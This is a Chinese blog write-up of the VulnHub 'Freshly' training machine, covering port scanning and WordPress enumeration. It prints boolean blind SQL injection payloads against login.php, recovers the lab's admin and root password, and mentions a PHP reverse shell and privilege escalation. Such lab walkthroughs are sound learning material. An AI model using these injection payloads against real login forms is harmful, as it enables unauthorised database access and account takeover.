---
title: "VulnHub · Freshly"
published: 2024-10-11T13:29:00.000+00:00
description: "这台也是用virtualbox打开的 挨个端口来看吧： 首先是80： 疑似线索： tumblr mdeo27ZZjB1r6pf3eo1 500.gif login.php存在sql注入，但是这种登录框一般是盲注，这里是布尔盲注，手动可能有点"
category: "VulnHub"
tags: ["Linux", "Web漏洞"]
draft: false
lang: zh_CN
---
这台也是用virtualbox打开的

## 端口扫描

![](./img-01.webp)

![](./img-02.webp)

![](./img-03.webp)

## 渗透

挨个端口来看吧：

首先是80：

![](./img-04.webp)

![](./img-05.webp)

![](./img-06.webp)

疑似线索：

tumblr_mdeo27ZZjB1r6pf3eo1_500.gif

![](./img-07.webp)

login.php存在sql注入，但是这种登录框一般是盲注，这里是布尔盲注，手动可能有点麻烦：

![](./img-08.webp)

443：

![](./img-09.webp)

发现wordpress了，先搞wordpress：

插件：

![](./img-10.webp)

用户：

![](./img-11.webp)

通过插件查找漏洞，找到两个可能的：

![](./img-12.webp)

![](./img-13.webp)

8080端口：

![](./img-14.webp)

![](./img-15.webp)

![](./img-16.webp)

只有80端口可以，看样子得写脚本了：

写了半天，发现没有burp好使：

## 测数据库长度：

payload: 

admin 'or length(database())=5#

数据库长度为5

![](./img-17.webp)

![](./img-18.webp)

## 测试数据库名：LOGIN

substr(database(),1,1)=‘a’

第一个字符：L

admin 'or substr(database(),1,1)='L'#

![](./img-19.webp)

burp操作如下：

![](./img-20.webp)

![](./img-21.webp)

![](./img-22.webp)

第二个字符：O

admin 'or substr(database(),2,1)='O'#

![](./img-23.webp)

第三个字符：G

![](./img-24.webp)

第四个字符：I

![](./img-25.webp)

第五个字符：N

![](./img-26.webp)

## 测试表数量

(select COUNT(*) from information_schema.tables where table_schema='login')=2

![](./img-27.webp)

## 测第一张名的长度

length(substr((select table_name from information_schema.tables where table_schema='login' limit 0,1),1))=9#

第一张表长度9：

![](./img-28.webp)

第二张表长度5：

length(substr((select table_name from information_schema.tables where table_schema='login' limit 1,1),1))=5#

![](./img-29.webp)

前面发现一个问题，使用字符串进行对比可能导致大小写的问题

ascii(substr((select table_name from information_schema.tables where table_schema='login' limit 0,1),1,1))>97

算了，我废了，我只能被迫用sqlmap了，找个时间我再写个脚本吧：

![](./img-30.webp)

SuperSecretPassword | admin

进入后台，改php文件反弹shell:

![](./img-31.webp)

## 提权

root密码和上面的一样：

SuperSecretPassword

![](./img-32.webp)

稍后研究一下布尔盲注的脚本：